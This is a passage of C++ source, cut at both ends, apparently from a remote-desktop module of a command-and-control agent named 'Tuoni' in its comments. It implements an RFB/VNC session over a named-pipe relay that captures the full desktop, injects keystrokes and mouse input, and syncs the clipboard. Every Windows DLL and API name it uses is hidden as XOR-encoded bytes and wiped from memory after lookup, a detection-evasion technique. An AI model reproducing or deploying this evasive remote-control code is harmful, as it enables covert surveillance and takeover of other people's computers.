            for (std::size_t index = 0u; index < unicodeCount_; ++index)
            {
                if (unicodePressed_[index] == scan)
                    return true;
            }
            return false;
        }

        void rememberUnicodeScan(WORD scan) noexcept
        {
            if (!hasUnicodeScan(scan) && unicodeCount_ < 128u)
                unicodePressed_[unicodeCount_++] = scan;
        }

        void forgetUnicodeScan(WORD scan) noexcept
        {
            for (std::size_t index = 0u; index < unicodeCount_; ++index)
            {
                if (unicodePressed_[index] == scan)
                {
                    unicodePressed_[index] = unicodePressed_[unicodeCount_ - 1u];
                    --unicodeCount_;
                    return;
                }
            }
        }

    private:
        struct Api final
        {
            int (WINAPI* getSystemMetrics)(int);
            HANDLE (WINAPI* setThreadDpiAwarenessContext)(HANDLE);
            BOOL (WINAPI* enumDisplayDevicesW)(LPCWSTR, DWORD, PDISPLAY_DEVICEW, DWORD);
            BOOL (WINAPI* enumDisplaySettingsExW)(LPCWSTR, DWORD, DEVMODEW*, DWORD);
            HDC (WINAPI* getDC)(HWND);
            int (WINAPI* releaseDC)(HWND, HDC);
            UINT (WINAPI* sendInput)(UINT, LPINPUT, int);
            BOOL (WINAPI* openClipboard)(HWND);
            BOOL (WINAPI* closeClipboard)();
            BOOL (WINAPI* emptyClipboard)();
            HANDLE (WINAPI* setClipboardData)(UINT, HANDLE);
            HDC (WINAPI* createCompatibleDC)(HDC);
            BOOL (WINAPI* deleteDC)(HDC);
            HBITMAP (WINAPI* createDIBSection)(HDC, const BITMAPINFO*, UINT, VOID**, HANDLE, DWORD);
            HGDIOBJ (WINAPI* selectObject)(HDC, HGDIOBJ);
            BOOL (WINAPI* deleteObject)(HGDIOBJ);
            BOOL (WINAPI* bitBlt)(HDC, int, int, int, int, HDC, int, int, DWORD);
            DWORD (WINAPI* getClipboardSequenceNumber)(void);
            BOOL (WINAPI* isClipboardFormatAvailable)(UINT);
            HANDLE (WINAPI* getClipboardData)(UINT);
        } api_;

        // The capture rectangle is the bounding box of every attached monitor in
        // physical pixels, or the virtualized virtual screen before per-thread
        // DPI contexts existed. It is re-read before each frame.
        bool readGeometry(int& x, int& y, int& width, int& height) noexcept
        {
            x = api_.getSystemMetrics(SM_XVIRTUALSCREEN);
            y = api_.getSystemMetrics(SM_YVIRTUALSCREEN);
            width = api_.getSystemMetrics(SM_CXVIRTUALSCREEN);
            height = api_.getSystemMetrics(SM_CYVIRTUALSCREEN);
            // Pre-thread-DPI Windows must not mix a virtualized GDI surface with
            // physical EnumDisplaySettingsEx bounds. Absolute input is
            // proportional across this same legacy virtual-desktop space.
            if (dpiScoped_)
            {
                int physicalX = 0;
                int physicalY = 0;
                int physicalWidth = 0;
                int physicalHeight = 0;
                // Falls back to the metrics above when a display reports no mode.
                if (readPhysicalVirtualScreen(physicalX, physicalY, physicalWidth, physicalHeight))
                {
                    x = physicalX;
                    y = physicalY;
                    width = physicalWidth;
                    height = physicalHeight;
                }
            }
            if (width <= 0 || height <= 0
                || static_cast<std::uint32_t>(width) > MaximumFramebufferDimension
                || static_cast<std::uint32_t>(height) > MaximumFramebufferDimension
                || static_cast<std::uint64_t>(width) * static_cast<std::uint64_t>(height)
                    > MaximumFramebufferPixels)
            {
                copyText(error_, sizeof(error_),
                    "The current interactive desktop geometry exceeds the supported bounds.");
                return false;
            }
            return true;
        }

        bool createSurface(int width, int height) noexcept
        {
            BITMAPINFO info{};
            info.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
            info.bmiHeader.biWidth = width;
            info.bmiHeader.biHeight = -height;
            info.bmiHeader.biPlanes = 1;
            info.bmiHeader.biBitCount = 32;
            info.bmiHeader.biCompression = BI_RGB;
            void* pixels = nullptr;
            bitmap_ = api_.createDIBSection(
                memory_, &info, DIB_RGB_COLORS, &pixels, nullptr, 0u);
            if (bitmap_ == nullptr || pixels == nullptr)
            {
                copyText(error_, sizeof(error_),
                    "The desktop capture buffer could not be created.");
                return false;
            }
            previous_ = api_.selectObject(memory_, bitmap_);
            if (previous_ == nullptr || previous_ == HGDI_ERROR)
            {
                copyText(error_, sizeof(error_),
                    "The desktop capture buffer could not be selected.");
                return false;
            }
            pixels_ = static_cast<std::uint8_t*>(pixels);
            width_ = static_cast<std::uint16_t>(width);
            height_ = static_cast<std::uint16_t>(height);
            // The next pointer event must re-position the cursor in the new space.
            cursorX_ = 0xffffu;
            cursorY_ = 0xffffu;
            return true;
        }

        bool readPhysicalVirtualScreen(
            int& left,
            int& top,
            int& width,
            int& height) noexcept
        {
            const DWORD requiredFields = DM_POSITION | DM_PELSWIDTH | DM_PELSHEIGHT;
            std::int64_t minimumX = (std::numeric_limits<std::int64_t>::max)();
            std::int64_t minimumY = (std::numeric_limits<std::int64_t>::max)();
            std::int64_t maximumX = (std::numeric_limits<std::int64_t>::min)();
            std::int64_t maximumY = (std::numeric_limits<std::int64_t>::min)();
            bool found = false;
            for (DWORD index = 0u; index != 64u; ++index)
            {
                DISPLAY_DEVICEW device{};
                device.cb = sizeof(device);
                if (api_.enumDisplayDevicesW(nullptr, index, &device, 0u) == FALSE)
                    break;
                if ((device.StateFlags & DISPLAY_DEVICE_ATTACHED_TO_DESKTOP) == 0u
                    || (device.StateFlags & DISPLAY_DEVICE_MIRRORING_DRIVER) != 0u
                    || device.DeviceName[0] == L'\0')
                    continue;

                DEVMODEW mode{};
                mode.dmSize = sizeof(mode);
                if (api_.enumDisplaySettingsExW(
                        device.DeviceName, ENUM_CURRENT_SETTINGS, &mode, 0u) == FALSE
                    || (mode.dmFields & requiredFields) != requiredFields
                    || mode.dmPelsWidth == 0u || mode.dmPelsHeight == 0u)
                    return false;
                const std::int64_t right = static_cast<std::int64_t>(mode.dmPosition.x)
                    + mode.dmPelsWidth;
                const std::int64_t bottom = static_cast<std::int64_t>(mode.dmPosition.y)
                    + mode.dmPelsHeight;
                if (right <= mode.dmPosition.x || bottom <= mode.dmPosition.y)
                    return false;
                minimumX = (std::min)(minimumX,
                    static_cast<std::int64_t>(mode.dmPosition.x));
                minimumY = (std::min)(minimumY,
                    static_cast<std::int64_t>(mode.dmPosition.y));
                maximumX = (std::max)(maximumX, right);
                maximumY = (std::max)(maximumY, bottom);
                found = true;
            }
            const std::int64_t maximumInt = (std::numeric_limits<int>::max)();
            const std::int64_t minimumInt = (std::numeric_limits<int>::min)();
            if (!found || minimumX < minimumInt || minimumY < minimumInt
                || maximumX > maximumInt || maximumY > maximumInt
                || maximumX - minimumX > maximumInt
                || maximumY - minimumY > maximumInt)
                return false;
            left = static_cast<int>(minimumX);
            top = static_cast<int>(minimumY);
            width = static_cast<int>(maximumX - minimumX);
            height = static_cast<int>(maximumY - minimumY);
            return width > 0 && height > 0;
        }

        static LONG normalizeAbsoluteCoordinate(
            std::uint16_t coordinate,
            std::uint16_t extent) noexcept
        {
            if (extent <= 1u)
                return 0;
            // Centre of the pixel: exact under both published 65535 and 65536
            // normalisations for every supported extent, so the last row and
            // column stay reachable and no click drifts onto a neighbour.
            const std::uint64_t centre =
                (static_cast<std::uint64_t>(2u * coordinate + 1u) * 32768u) / extent;
            return static_cast<LONG>((std::min)(centre, static_cast<std::uint64_t>(65535u)));
        }

        static void eraseDecodedName(char* name, std::size_t length) noexcept
        {
            volatile char* cursor = name;
            while (length-- != 0u)
                *cursor++ = '\0';
        }

        template<std::size_t Length>
        HMODULE loadMasked(const std::uint8_t (&encoded)[Length]) noexcept
        {
            char name[Length + 1u]{};
            for (std::size_t index = 0u; index < Length; ++index)
                name[index] = static_cast<char>(encoded[index] ^ 0xa7u);
            HMODULE module = LoadLibraryA(name);
            eraseDecodedName(name, sizeof(name));
            return module;
        }

        template<typename Function, std::size_t Length>
        bool resolveMasked(
            HMODULE module,
            const std::uint8_t (&encoded)[Length],
            Function& result) noexcept
        {
            static_assert(sizeof(Function) == sizeof(FARPROC),
                "Windows function-pointer representation changed");
            char name[Length + 1u]{};
            for (std::size_t index = 0u; index < Length; ++index)
                name[index] = static_cast<char>(encoded[index] ^ 0xa7u);
            FARPROC address = GetProcAddress(module, name);
            eraseDecodedName(name, sizeof(name));
            if (address == nullptr)
                return false;
            std::memcpy(&result, &address, sizeof(result));
            return true;
        }

        bool loadApi() noexcept
        {
            static const std::uint8_t userName[] = {
                0xd2u, 0xd4u, 0xc2u, 0xd5u, 0x94u, 0x95u, 0x89u, 0xc3u, 0xcbu, 0xcbu};
            static const std::uint8_t graphicsName[] = {
                0xc0u, 0xc3u, 0xceu, 0x94u, 0x95u, 0x89u, 0xc3u, 0xcbu, 0xcbu};
            static const std::uint8_t getSystemMetricsName[] = {
                0xe0u, 0xc2u, 0xd3u, 0xf4u, 0xdeu, 0xd4u, 0xd3u, 0xc2u,
                0xcau, 0xeau, 0xc2u, 0xd3u, 0xd5u, 0xceu, 0xc4u, 0xd4u};
            static const std::uint8_t setThreadDpiAwarenessName[] = {
                0xf4u, 0xc2u, 0xd3u, 0xf3u, 0xcfu, 0xd5u, 0xc2u, 0xc6u,
                0xc3u, 0xe3u, 0xd7u, 0xceu, 0xe6u, 0xd0u, 0xc6u, 0xd5u,
                0xc2u, 0xc9u, 0xc2u, 0xd4u, 0xd4u, 0xe4u, 0xc8u, 0xc9u,
                0xd3u, 0xc2u, 0xdfu, 0xd3u};
            static const std::uint8_t enumDisplayDevicesName[] = {
                0xe2u, 0xc9u, 0xd2u, 0xcau, 0xe3u, 0xceu, 0xd4u, 0xd7u,
                0xcbu, 0xc6u, 0xdeu, 0xe3u, 0xc2u, 0xd1u, 0xceu, 0xc4u,
                0xc2u, 0xd4u, 0xf0u};
            static const std::uint8_t enumDisplaySettingsName[] = {
                0xe2u, 0xc9u, 0xd2u, 0xcau, 0xe3u, 0xceu, 0xd4u, 0xd7u,
                0xcbu, 0xc6u, 0xdeu, 0xf4u, 0xc2u, 0xd3u, 0xd3u, 0xceu,
                0xc9u, 0xc0u, 0xd4u, 0xe2u, 0xdfu, 0xf0u};
            static const std::uint8_t getDcName[] = {
                0xe0u, 0xc2u, 0xd3u, 0xe3u, 0xe4u};
            static const std::uint8_t releaseDcName[] = {
                0xf5u, 0xc2u, 0xcbu, 0xc2u, 0xc6u, 0xd4u, 0xc2u, 0xe3u, 0xe4u};
            static const std::uint8_t sendInputName[] = {
                0xf4u, 0xc2u, 0xc9u, 0xc3u, 0xeeu, 0xc9u, 0xd7u, 0xd2u, 0xd3u};
            static const std::uint8_t openClipboardName[] = {
                0xe8u, 0xd7u, 0xc2u, 0xc9u, 0xe4u, 0xcbu, 0xceu,
                0xd7u, 0xc5u, 0xc8u, 0xc6u, 0xd5u, 0xc3u};
            static const std::uint8_t closeClipboardName[] = {
                0xe4u, 0xcbu, 0xc8u, 0xd4u, 0xc2u, 0xe4u, 0xcbu,
                0xceu, 0xd7u, 0xc5u, 0xc8u, 0xc6u, 0xd5u, 0xc3u};
            static const std::uint8_t emptyClipboardName[] = {
                0xe2u, 0xcau, 0xd7u, 0xd3u, 0xdeu, 0xe4u, 0xcbu,
                0xceu, 0xd7u, 0xc5u, 0xc8u, 0xc6u, 0xd5u, 0xc3u};
            static const std::uint8_t setClipboardName[] = {
                0xf4u, 0xc2u, 0xd3u, 0xe4u, 0xcbu, 0xceu, 0xd7u, 0xc5u,
                0xc8u, 0xc6u, 0xd5u, 0xc3u, 0xe3u, 0xc6u, 0xd3u, 0xc6u};
            static const std::uint8_t createCompatibleDcName[] = {
                0xe4u, 0xd5u, 0xc2u, 0xc6u, 0xd3u, 0xc2u, 0xe4u, 0xc8u, 0xcau,
                0xd7u, 0xc6u, 0xd3u, 0xceu, 0xc5u, 0xcbu, 0xc2u, 0xe3u, 0xe4u};
            static const std::uint8_t deleteDcName[] = {
                0xe3u, 0xc2u, 0xcbu, 0xc2u, 0xd3u, 0xc2u, 0xe3u, 0xe4u};
            static const std::uint8_t createDibName[] = {
                0xe4u, 0xd5u, 0xc2u, 0xc6u, 0xd3u, 0xc2u, 0xe3u, 0xeeu,
                0xe5u, 0xf4u, 0xc2u, 0xc4u, 0xd3u, 0xceu, 0xc8u, 0xc9u};
            static const std::uint8_t selectObjectName[] = {
                0xf4u, 0xc2u, 0xcbu, 0xc2u, 0xc4u, 0xd3u,
                0xe8u, 0xc5u, 0xcdu, 0xc2u, 0xc4u, 0xd3u};
            static const std::uint8_t deleteObjectName[] = {
                0xe3u, 0xc2u, 0xcbu, 0xc2u, 0xd3u, 0xc2u,
                0xe8u, 0xc5u, 0xcdu, 0xc2u, 0xc4u, 0xd3u};
            static const std::uint8_t bitBltName[] = {
                0xe5u, 0xceu, 0xd3u, 0xe5u, 0xcbu, 0xd3u};
            static const std::uint8_t getClipboardSequenceNumberName[] = {
                0xe0u, 0xc2u, 0xd3u, 0xe4u, 0xcbu, 0xceu, 0xd7u, 0xc5u,
                0xc8u, 0xc6u, 0xd5u, 0xc3u, 0xf4u, 0xc2u, 0xd6u, 0xd2u,
                0xc2u, 0xc9u, 0xc4u, 0xc2u, 0xe9u, 0xd2u, 0xcau, 0xc5u,
                0xc2u, 0xd5u};
            static const std::uint8_t isClipboardFormatAvailableName[] = {
                0xeeu, 0xd4u, 0xe4u, 0xcbu, 0xceu, 0xd7u, 0xc5u, 0xc8u,
                0xc6u, 0xd5u, 0xc3u, 0xe1u, 0xc8u, 0xd5u, 0xcau, 0xc6u,
                0xd3u, 0xe6u, 0xd1u, 0xc6u, 0xceu, 0xcbu, 0xc6u, 0xc5u,
                0xcbu, 0xc2u};
            static const std::uint8_t getClipboardDataName[] = {
                0xe0u, 0xc2u, 0xd3u, 0xe4u, 0xcbu, 0xceu, 0xd7u, 0xc5u,
                0xc8u, 0xc6u, 0xd5u, 0xc3u, 0xe3u, 0xc6u, 0xd3u, 0xc6u};

            user_ = loadMasked(userName);
            graphics_ = loadMasked(graphicsName);
            const bool required = user_ != nullptr && graphics_ != nullptr
                && resolveMasked(user_, getSystemMetricsName, api_.getSystemMetrics)
                && resolveMasked(user_, enumDisplayDevicesName, api_.enumDisplayDevicesW)
                && resolveMasked(user_, enumDisplaySettingsName, api_.enumDisplaySettingsExW)
                && resolveMasked(user_, getDcName, api_.getDC)
                && resolveMasked(user_, releaseDcName, api_.releaseDC)
                && resolveMasked(user_, sendInputName, api_.sendInput)
                && resolveMasked(user_, openClipboardName, api_.openClipboard)
                && resolveMasked(user_, closeClipboardName, api_.closeClipboard)
                && resolveMasked(user_, emptyClipboardName, api_.emptyClipboard)
                && resolveMasked(user_, setClipboardName, api_.setClipboardData)
                && resolveMasked(graphics_, createCompatibleDcName, api_.createCompatibleDC)
                && resolveMasked(graphics_, deleteDcName, api_.deleteDC)
                && resolveMasked(graphics_, createDibName, api_.createDIBSection)
                && resolveMasked(graphics_, selectObjectName, api_.selectObject)
                && resolveMasked(graphics_, deleteObjectName, api_.deleteObject)
                && resolveMasked(graphics_, bitBltName, api_.bitBlt);
            if (!required)
                return false;
            (void)resolveMasked(user_, setThreadDpiAwarenessName,
                api_.setThreadDpiAwarenessContext);
            // Target-to-viewer clipboard needs these; older Windows keeps the
            // viewer-to-target direction only.
            (void)resolveMasked(user_, getClipboardSequenceNumberName,
                api_.getClipboardSequenceNumber);
            (void)resolveMasked(user_, isClipboardFormatAvailableName,
                api_.isClipboardFormatAvailable);
            (void)resolveMasked(user_, getClipboardDataName, api_.getClipboardData);
            return true;
        }

        static WORD keysymToVirtualKey(std::uint32_t keysym) noexcept
        {
            // Preserve real virtual-key events for printable keys that take part
            // in modifier chords (Ctrl+C, Alt+F4, Win+R, and similar). VNC
            // viewers send the modifier state as separate KeyEvent messages;
            // printable keysyms that do not have a stable VK remain Unicode
            // events below so normal text still works across keyboard layouts.
            if ((keysym >= static_cast<std::uint32_t>('a')
                    && keysym <= static_cast<std::uint32_t>('z'))
                || (keysym >= static_cast<std::uint32_t>('A')
                    && keysym <= static_cast<std::uint32_t>('Z')))
                return static_cast<WORD>(keysym & ~0x20u);
            if (keysym >= static_cast<std::uint32_t>('0')
                && keysym <= static_cast<std::uint32_t>('9'))
                return static_cast<WORD>(keysym);
            switch (keysym)
            {
            case 0x08u:
            case 0xff08u: return VK_BACK;
            case 0x09u:
            case 0xff09u: return VK_TAB;
            case 0x0du:
            case 0xff0du: return VK_RETURN;
            case 0x1bu:
            case 0xff1bu: return VK_ESCAPE;
            case 0x20u: return VK_SPACE;
            case 0xff50u: return VK_HOME;
            case 0xff51u: return VK_LEFT;
            case 0xff52u: return VK_UP;
            case 0xff53u: return VK_RIGHT;
            case 0xff54u: return VK_DOWN;
            case 0xff55u: return VK_PRIOR;
            case 0xff56u: return VK_NEXT;
            case 0xff57u: return VK_END;
            case 0xff63u: return VK_INSERT;
            case 0xffffu: return VK_DELETE;
            case 0xff14u: return VK_SCROLL;
            case 0xff7fu: return VK_NUMLOCK;
            case 0xffe1u: return VK_LSHIFT;
            case 0xffe2u: return VK_RSHIFT;
            case 0xffe3u: return VK_LCONTROL;
            case 0xffe4u: return VK_RCONTROL;
            case 0xffe5u: return VK_CAPITAL;
            case 0xffe7u: return VK_LWIN;
            case 0xffe8u: return VK_RWIN;
            case 0xffe9u: return VK_LMENU;
            case 0xffeau: return VK_RMENU;
            case 0xffebu: return VK_LWIN;
            case 0xffecu: return VK_RWIN;
            case 0xff8du: return VK_RETURN;
            case 0xffaau: return VK_MULTIPLY;
            case 0xffabu: return VK_ADD;
            case 0xffadu: return VK_SUBTRACT;
            case 0xffaeu: return VK_DECIMAL;
            case 0xffafu: return VK_DIVIDE;
            default:
                if (keysym >= 0xffbeu && keysym <= 0xffc9u)
                    return static_cast<WORD>(VK_F1 + (keysym - 0xffbeu));
                return 0u;
            }
        }

        static bool isExtendedVirtualKey(WORD key) noexcept
        {
            return key == VK_RCONTROL || key == VK_RMENU || key == VK_LWIN
                || key == VK_RWIN || key == VK_INSERT || key == VK_DELETE
                || key == VK_HOME || key == VK_END || key == VK_PRIOR
                || key == VK_NEXT || key == VK_LEFT || key == VK_RIGHT
                || key == VK_UP || key == VK_DOWN || key == VK_NUMLOCK
                || key == VK_DIVIDE;
        }

        HMODULE user_;
        HMODULE graphics_;
        HDC screen_;
        HDC memory_;
        HBITMAP bitmap_;
        HGDIOBJ previous_;
        std::uint8_t* pixels_;
        int originX_;
        int originY_;
        std::uint16_t width_;
        std::uint16_t height_;
            HANDLE previousDpiContext_;
            bool dpiScoped_;
        bool pressed_[256];
        WORD unicodePressed_[128];
        std::size_t unicodeCount_;
        std::uint8_t buttons_;
        std::uint16_t cursorX_;
        std::uint16_t cursorY_;
        DWORD clipboardSequence_;
        bool inputRejected_;
        char error_[MaximumDiagnostic];

        LocalSurface(const LocalSurface&) = delete;
        LocalSurface& operator=(const LocalSurface&) = delete;
    };

    enum class ReadOutcome : std::uint8_t
    {
        Ok,
        Detached,
        Stopped,
        Failed,
        // No viewer bytes arrived within the polling interval.
        Idle
    };

    // RFB pseudo-encoding -223: the viewer accepts DesktopSize resize updates.
    constexpr std::uint32_t DesktopSizeEncoding = 0xffffff21u;
    constexpr std::uint32_t ExtendedDesktopSizeEncoding = 0xfffffeccu;
    constexpr DWORD PollSlice = 250u;
    // The control loop wakes this often to forward target clipboard changes.
    constexpr DWORD ControlIdleMilliseconds = 200u;

    class ViewerReader final
    {
    public:
        explicit ViewerReader(VncRelayQueue& queue) noexcept
            : queue_(queue), buffer_(static_cast<std::uint8_t*>(
                  HeapAlloc(GetProcessHeap(), 0u, MaximumViewerInput))),
              offset_(0u), length_(0u), attached_(true), failed_(false)
        {
        }

        ~ViewerReader() noexcept
        {
            if (buffer_ != nullptr)
                (void)HeapFree(GetProcessHeap(), 0u, buffer_);
        }

        bool usable() const noexcept { return buffer_ != nullptr; }
        bool failed() const noexcept { return failed_; }
        bool attached() const noexcept { return attached_; }

        // Blocking read of exactly `requested` bytes. Idle means the stream stayed
        // empty for idleMilliseconds without anything being consumed.
        ReadOutcome read(
            std::uint8_t* output,
            std::size_t requested,
            DWORD idleMilliseconds) noexcept
        {
            if ((requested != 0u && output == nullptr) || requested > MaximumViewerInput)
                return ReadOutcome::Failed;
            DWORD waited = 0u;
            while (length_ < requested)
            {
                if (!compact())
                    return ReadOutcome::Failed;
                const DWORD slice = idleMilliseconds == INFINITE ? PollSlice
                    : (std::min)(idleMilliseconds - waited, PollSlice);
                VncRelayQueue::Record record{};
                if (queue_.wait(record, slice))
                {
                    const ReadOutcome appended = append(record);
                    if (appended != ReadOutcome::Ok)
                        return appended;
                    continue;
                }
                if (queue_.stopRequested() || queue_.gracefulStopRequested())
                    return ReadOutcome::Stopped;
                if (queue_.failed())
                    return ReadOutcome::Failed;
                if (idleMilliseconds == INFINITE)
                    continue;
                waited += slice;
                if (waited >= idleMilliseconds)
                    return ReadOutcome::Idle;
            }
            if (requested != 0u)
                std::memcpy(output, buffer_ + offset_, requested);
            offset_ += requested;
            length_ -= requested;
            return ReadOutcome::Ok;
        }

        // Non-blocking look at buffered bytes. Queued records are pulled in but
        // never waited for, so a frame in progress can keep applying viewer input.
        bool peek(std::uint8_t* output, std::size_t requested) noexcept
        {
            if (failed_ || output == nullptr || requested > MaximumViewerInput)
                return false;
            for (unsigned guard = 0u; guard < 64u && length_ < requested; ++guard)
            {
                if (!compact())
                    return false;
                VncRelayQueue::Record record{};
                if (!queue_.wait(record, 0u))
                    break;
                if (append(record) == ReadOutcome::Failed)
                    return false;
            }
            if (length_ < requested)
                return false;
            std::memcpy(output, buffer_ + offset_, requested);
            return true;
        }

        // Drops bytes returned by a successful peek.
        void consume(std::size_t count) noexcept
        {
            if (count > length_)
                count = length_;
            offset_ += count;
            length_ -= count;
        }

    private:
        // Copies one relay record into the stream. Detached marks the clean
        // DETACH record; Failed is anything that is not bounded viewer data.
        ReadOutcome append(VncRelayQueue::Record& record) noexcept
        {
            ReadOutcome outcome = ReadOutcome::Ok;
            if (record.type == RelayDetach && record.length == 0u)
            {
                attached_ = false;
                outcome = ReadOutcome::Detached;
            }
            else if (record.type != RelayData
                || record.length > MaximumViewerInput - length_)
            {
                outcome = ReadOutcome::Failed;
            }
            else if (record.length != 0u)
            {
                if (offset_ + length_ > MaximumViewerInput - record.length)
                {
                    std::memmove(buffer_, buffer_ + offset_, length_);
                    offset_ = 0u;
                }
                std::memcpy(buffer_ + offset_ + length_, record.data, record.length);
                length_ += static_cast<std::size_t>(record.length);
            }
            queue_.release(record);
            if (outcome == ReadOutcome::Failed)
                failed_ = true;
            return outcome;
        }

        bool compact() noexcept
        {
            if (buffer_ == nullptr)
                return false;
            if (offset_ != 0u && (length_ == 0u
                || offset_ + length_ == MaximumViewerInput))
            {
                if (length_ != 0u)
                    std::memmove(buffer_, buffer_ + offset_, length_);
                offset_ = 0u;
            }
            return true;
        }

        VncRelayQueue& queue_;
        std::uint8_t* buffer_;
        std::size_t offset_;
        std::size_t length_;
        bool attached_;
        bool failed_;

        ViewerReader(const ViewerReader&) = delete;
        ViewerReader& operator=(const ViewerReader&) = delete;
    };

    class ViewerWriter final
    {
    public:
        ViewerWriter(ExecUnitUtils::CommunicationNamedPipesCommand& pipe,
            VncRelayQueue& queue) noexcept
            : pipe_(pipe), queue_(queue), staging_(static_cast<std::uint8_t*>(
                  HeapAlloc(GetProcessHeap(), 0u, MaximumRelayPayload))), used_(0u), failed_(false)
        {
        }

        ~ViewerWriter() noexcept
        {
            if (staging_ != nullptr)
                (void)HeapFree(GetProcessHeap(), 0u, staging_);
        }

        bool usable() const noexcept { return staging_ != nullptr; }

        bool write(const std::uint8_t* data, std::size_t length) noexcept
        {
            if (failed_ || (length != 0u && data == nullptr))
                return false;
            while (length != 0u)
            {
                if (queue_.stopRequested() || queue_.gracefulStopRequested()
                    || queue_.failed() || !pipe_.IsActive())
                    return false;
                const std::size_t available = MaximumRelayPayload - used_;
                const std::size_t amount = (std::min)(available, length);
                std::memcpy(staging_ + used_, data, amount);
                used_ += amount;
                data += amount;
                length -= amount;
                if (used_ == MaximumRelayPayload && !flush())
                    return false;
            }
            return true;
        }

        bool flush() noexcept
        {
            if (failed_ || queue_.stopRequested() || queue_.gracefulStopRequested()
                || queue_.failed() || !pipe_.IsActive())
                return false;
            if (used_ == 0u)
                return true;
            std::vector<std::uint8_t> record;
            bool sent = false;
            if (makeRelayRecord(RelayData, staging_, static_cast<std::uint32_t>(used_), record))
            {
                try
                {
                    sent = pipe_.sendResult(record);
                }
                catch (...)
                {
                    sent = false;
                }
            }
            if (!sent)
            {
                failed_ = true;
                used_ = 0u;
                return false;
            }
            used_ = 0u;
            return true;
        }

    private:
        ExecUnitUtils::CommunicationNamedPipesCommand& pipe_;
        VncRelayQueue& queue_;
        std::uint8_t* staging_;
        std::size_t used_;
        bool failed_;

        ViewerWriter(const ViewerWriter&) = delete;
        ViewerWriter& operator=(const ViewerWriter&) = delete;
    };

    struct PixelFormat final
    {
        std::uint8_t bitsPerPixel;
        std::uint8_t depth;
        bool bigEndian;
        std::uint16_t redMax;
        std::uint16_t greenMax;
        std::uint16_t blueMax;
        std::uint8_t redShift;
        std::uint8_t greenShift;
        std::uint8_t blueShift;

        static PixelFormat defaults() noexcept
        {
            PixelFormat value{};
            value.bitsPerPixel = 32u;
            value.depth = 24u;
            value.bigEndian = false;
            value.redMax = 255u;
            value.greenMax = 255u;
            value.blueMax = 255u;
            value.redShift = 16u;
            value.greenShift = 8u;
            value.blueShift = 0u;
            return value;
        }

        bool decode(const std::uint8_t* bytes) noexcept
        {
            if (bytes == nullptr)
                return false;
            const std::uint8_t bpp = bytes[0];
            const std::uint8_t channelDepth = bytes[1];
            const bool endian = bytes[2] != 0u;
            const bool trueColor = bytes[3] == 1u;
            const std::uint16_t red = readBig16(bytes + 4u);
            const std::uint16_t green = readBig16(bytes + 6u);
            const std::uint16_t blue = readBig16(bytes + 8u);
            if ((bpp != 8u && bpp != 16u && bpp != 32u) || channelDepth == 0u
                || channelDepth > bpp || bytes[2] > 1u || !trueColor
                || bytes[13] != 0u || bytes[14] != 0u || bytes[15] != 0u)
                return false;
            std::uint64_t redMask = 0u;
            std::uint64_t greenMask = 0u;
            std::uint64_t blueMask = 0u;
            std::uint8_t redBits = 0u;
            std::uint8_t greenBits = 0u;
            std::uint8_t blueBits = 0u;
            if (!componentMask(red, bytes[10], bpp, redMask, redBits)
                || !componentMask(green, bytes[11], bpp, greenMask, greenBits)
                || !componentMask(blue, bytes[12], bpp, blueMask, blueBits)
                || static_cast<unsigned int>(redBits + greenBits + blueBits) > channelDepth
                || (redMask & greenMask) != 0u || (redMask & blueMask) != 0u
                || (greenMask & blueMask) != 0u)
                return false;
            bitsPerPixel = bpp;
            depth = channelDepth;
            bigEndian = endian;
            redMax = red;
            greenMax = green;
            blueMax = blue;
            redShift = bytes[10];
            greenShift = bytes[11];
            blueShift = bytes[12];
            return true;
        }

        std::size_t bytesPerPixel() const noexcept { return bitsPerPixel / 8u; }

        void emit(const std::uint8_t* bgrx, std::uint8_t* output) const noexcept
        {
            const std::uint32_t red = (static_cast<std::uint32_t>(bgrx[2]) * redMax + 127u) / 255u;
            const std::uint32_t green = (static_cast<std::uint32_t>(bgrx[1]) * greenMax + 127u) / 255u;
            const std::uint32_t blue = (static_cast<std::uint32_t>(bgrx[0]) * blueMax + 127u) / 255u;
            const std::uint32_t pixel = (red << redShift) | (green << greenShift) | (blue << blueShift);
            const std::size_t size = bytesPerPixel();
            for (std::size_t index = 0u; index < size; ++index)
            {
                const std::size_t shiftIndex = bigEndian ? size - index - 1u : index;
                output[index] = static_cast<std::uint8_t>((pixel >> (shiftIndex * 8u)) & 0xffu);
            }
        }
    };

    struct Rectangle final
    {
        std::uint16_t x;
        std::uint16_t y;
        std::uint16_t width;
        std::uint16_t height;
    };

    // One attached viewer. The RFB thread owns every desktop handle: capture,
    // input and clipboard never run on another thread and nothing outlives run().
    class RfbSession final
    {
    public:
        RfbSession(
            ExecUnitUtils::CommunicationNamedPipesCommand& pipe,
            VncRelayQueue& queue,
            const VncRuntimeConfiguration& configuration) noexcept
            : pipe_(pipe), queue_(queue), configuration_(configuration), reader_(queue),
              writer_(pipe, queue), format_(PixelFormat::defaults()), surface_(), previous_(nullptr),
              validTiles_(nullptr), rectangles_(nullptr), row_(nullptr), frameBytes_(0u),
              tileColumns_(0u), tileRows_(0u), rawAllowed_(true), desktopSizeAllowed_(false),
              updateQueued_(false), requestX_(0u), requestY_(0u), requestWidth_(0u),
              requestHeight_(0u), requestIncremental_(false), lastFrame_(0ull),
              inputNoticeSent_(false), clipboardText_(), error_{}
        {
        }

        ~RfbSession() noexcept
        {
            (void)surface_.releaseInputs();
            releaseBuffers();
        }

        const char* error() const noexcept { return error_; }

        // True only for a clean viewer detach or a relayed shutdown. A Tuoni stop
        // returns false without recording an error: Main reports it as an
        // operator-initiated, graceful end.
        bool run() noexcept
        {
            error_[0] = '\0';
            if (!reader_.usable() || !writer_.usable())
                return fail("The viewer relay buffers could not be allocated.");
            if (!surface_.initialize())
                return fail(surface_.error());
            if (!resetBuffers())
                return fail("Memory for the desktop frame could not be allocated.");
            if (!handshake())
            {
                // A viewer that leaves during the handshake is a clean detach, and
                // a stop or shutdown is not a viewer error either.
                if (!reader_.attached() || queue_.gracefulStopRequested())
                    return true;
                if (queue_.stopRequested())
                    return false;
                if (error_[0] == '\0')
                    (void)fail("The viewer did not complete the RFB 3.8 handshake.");
                return false;
            }

            while (reader_.attached() && !queue_.stopRequested() && !queue_.failed()
                && !queue_.gracefulStopRequested() && pipe_.IsActive())
            {
                std::uint8_t messageType = 0u;
                const ReadOutcome typeOutcome =
                    reader_.read(&messageType, 1u, ControlIdleMilliseconds);
                if (typeOutcome == ReadOutcome::Detached)
                    return true;
                if (typeOutcome == ReadOutcome::Idle)
                {
                    if (!pollClipboard())
                        return false;
                    continue;
                }
                if (typeOutcome != ReadOutcome::Ok)
                {
